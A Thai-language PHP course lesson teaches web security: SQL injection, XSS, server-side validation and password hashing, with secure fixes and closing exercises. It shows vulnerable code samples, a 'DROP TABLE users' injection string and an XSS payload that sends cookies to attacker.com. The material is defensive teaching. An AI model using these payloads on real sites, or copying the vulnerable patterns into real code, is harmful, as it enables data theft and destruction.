# ขั้นที่ 6: มาตรฐานความปลอดภัย & ข้อควรระวัง (Security & Best Practices)
> **ระยะเวลาโดยประมาณ:** 45 นาที  
> **เป้าหมาย:** ทำความเข้าใจช่องโหว่ยอดฮิตในเว็บแอปพลิเคชัน (OWASP Top 10), รู้วิธีการป้องกัน SQL Injection, XSS, การ Validate ข้อมูลฝั่งเซิร์ฟเวอร์ และมอบหมายแบบฝึกหัดพัฒนาต่อยอด

---

## 1. ช่องโหว่ที่ 1: SQL Injection (SQLi)

### 🔴 สาเหตุและการโจมตี:
เกิดจากการนำค่าตัวแปรที่รับมาจากผู้ใช้งาน (User Input) ไปต่อสตริง (String Concatenation) เข้ากับคำสั่ง SQL โดยตรง:

```php
// ❌ ตัวอย่างโค้ดที่มีช่องโหว่ร้ายแรง (Vulnerable Code)
$id = $_GET['id'];
$sql = "SELECT * FROM products WHERE id = " . $id;
$result = $pdo->query($sql);
```

**สิ่งที่แฮกเกอร์ส่งเข้ามา:**  
`edit.php?id=1 OR 1=1; DROP TABLE users;--`  
คำสั่ง SQL จะถูกเปลี่ยนความหมายทันที ส่งผลให้ข้อมูลรั่วไหลหรือตารางถูกลบทิ้งทั้งฐานข้อมูล!

### 🟢 วิธีแก้ไขที่ถูกต้อง: ใช้ PDO Prepared Statements 100%
Prepared Statement จะทำการ "แยกส่วนของคำสั่ง SQL (Logic)" ออกจาก "ส่วนของข้อมูล (Data)" ข้อมูลที่ส่งเข้ามาจะถูกมองเป็นเพียงแค่ Literal Value เสมอ ไม่สามารถเปลี่ยนโครงสร้างของคำสั่ง SQL ได้:

```php
// ✅ ตัวอย่างโค้ดที่ปลอดภัย (Secure Code)
$id = $_GET['id'];
$stmt = $pdo->prepare("SELECT * FROM products WHERE id = :id");
$stmt->execute([':id' => $id]);
$result = $stmt->fetch();
```

---

## 2. ช่องโหว่ที่ 2: Cross-Site Scripting (XSS)

### 🔴 สาเหตุและการโจมตี:
เกิดจากการนำข้อมูลที่รับมาจากผู้ใช้ (เช่น ชื่อสินค้า, ข้อความคอมเมนต์) ไปแสดงผลบนหน้าเว็บ HTML โดยไม่มีการกรองหรือแปลงอักขระพิเศษ:

```php
// ❌ ตัวอย่างโค้ดที่มีช่องโหว่ XSS
echo "<h3>" . $row['name'] . "</h3>";
```

**สิ่งที่แฮกเกอร์กรอกในชื่อสินค้า:**  
`<script>fetch('http://attacker.com/steal?cookie=' + document.cookie);</script>`  
เมื่อมีผู้ใช้คนอื่นเปิดเข้ามาดูหน้าเว็บ สคริปต์ของแฮกเกอร์จะถูกรันบน Browser ของเหยื่อทันที ขโมย Session หรือขโมยรหัสผ่านได้!

### 🟢 วิธีแก้ไข: ใช้ `htmlspecialchars()` เสมอ
แปลงอักขระพิเศษอย่าง `<`, `>`, `"`, `'`, `&` ให้เป็น HTML Entities (เช่น `<` กลายเป็น `&lt;`):

```php
// ✅ ตัวอย่างโค้ดที่ปลอดภัย (Secure Code)
echo "<h3>" . htmlspecialchars($row['name'], ENT_QUOTES, 'UTF-8') . "</h3>";
```

💡 **เทคนิคสร้าง Helper Function สั้นๆ เพื่อง่ายต่อการเรียกใช้:**
```php
function e($string) {
    return htmlspecialchars((string)$string, ENT_QUOTES, 'UTF-8');
}

// ใช้งาน:
echo "<h3>" . e($row['name']) . "</h3>";
```

---

## 3. การตรวจสอบข้อมูลฝั่งเซิร์ฟเวอร์ (Server-Side Validation)

> [!WARNING]
> **ทำไมการใส่ `required` หรือ `type="number"` ใน HTML Form ถึงไม่เพียงพอ?**  
> เพราะผู้ใช้งานหรือแฮกเกอร์สามารถคลิกขวา `Inspect Element` แล้วลบแท็ก `required` ออกได้ หรือสามารถยิงข้อมูลผ่านโปรแกรมอย่าง **Postman / cURL** ตรงเข้าสู่เซิร์ฟเวอร์ได้โดยไม่ต้องผ่านหน้าเว็บเบราว์เซอร์

### กฎเหล็กของการ Validate: "Never Trust User Input"
ตรวจสอบค่าทุกครั้งก่อนบันทึกเสมอ:
1. **ตัดช่องว่างส่วนเกิน:** `trim($_POST['field'])`
2. **ตรวจเช็กค่าว่าง:** `if (empty($name)) { ... }`
3. **ตรวจเช็กชนิดตัวเลข:** `if (!is_numeric($price) || $price < 0) { ... }`
4. **ตรวจเช็กลำดับค่าหรือรูปแบบ (Format):** ใช้ `filter_var($email, FILTER_VALIDATE_EMAIL)` สำหรับอีเมล

---

## 4. การจัดการรหัสผ่านอย่างปลอดภัย (Password Hashing)

หากระบบมีการทำระบบสมาชิก (Login / Register):

- ❌ **ห้ามเก็บรหัสผ่านเป็น Plaintext เด็ดขาด** (เช่น `123456`)
- ❌ **ห้ามใช้ `md5()` หรือ `sha1()`** เพราะถอดรหัส (Crack) ได้ง่ายมากด้วย Rainbow Table
- ✅ **ให้ใช้ฟังก์ชัน `password_hash()` และ `password_verify()` ของ PHP:**

```php
// 1. ตอนสมัครสมาชิก (Register) - แฮชรหัสผ่านก่อนบันทึกลง Database
$plainPassword = $_POST['password'];
$hashedPassword = password_hash($plainPassword, PASSWORD_DEFAULT);
// บันทึก $hashedPassword ลงตาราง users

// 2. ตอนเข้าสู่ระบบ (Login) - ตรวจสอบรหัสผ่าน
if (password_verify($inputPassword, $user['password_hash'])) {
    // รหัสผ่านถูกต้อง เข้าสู่ระบบสำเร็จ
} else {
    // รหัสผ่านไม่ถูกต้อง
}
```

---

## 5. สรุปภาพรวมหลักสูตร & แบบฝึกหัดท้าทาย (Assignments)

ยินดีด้วย! คุณได้เรียนรู้ครบวงจรตั้งแต่สถาปัตยกรรมระบบ, การออกแบบฐานข้อมูล, การเขียนคำสั่ง SQL, การเชื่อมต่อ PDO, การทำระบบ CRUD ไปจนถึงมาตรฐานความปลอดภัยระดับมืออาชีพ

### 🏆 โจทย์ท้าทายเพื่อต่อยอดทักษะ (Challenge Tasks):

| โจทย์ | คำอธิบาย | ทักษะที่ได้ฝึกฝน |
| :--- | :--- | :--- |
| **โจทย์ที่ 1: ระบบค้นหาสินค้า (Search Filter)** | เพิ่มช่องค้นหาในหน้า `index.php` ให้สามารถค้นหาตามชื่อสินค้า หรือกรองเฉพาะหมวดหมู่ที่เลือกได้ | การใช้ `LIKE :keyword` และ `WHERE` แบบ Dynamic |
| **โจทย์ที่ 2: ระบบแบ่งหน้า (Pagination)** | กรณีสินค้ามี 100+ ชิ้น ให้แสดงผลหน้าละ 10 ชิ้น พร้อมปุ่มเปลี่ยนหน้า 1, 2, 3... | การใช้ `COUNT(*)`, คำนวณเลขหน้า, คำสั่ง `LIMIT` และ `OFFSET` |
| **โจทย์ที่ 3: ระบบอัปโหลดรูปภาพสินค้า (Image Upload)** | เพิ่มช่องอัปโหลดรูปสินค้าในหน้า Create/Edit ตรวจสอบนามสกุลไฟล์ (`.jpg`, `.png`, `.webp`) และตั้งชื่อไฟล์ใหม่ด้วย `uniqid()` | ฟังก์ชัน `$_FILES`, `move_uploaded_file()`, MIME Type Validation |
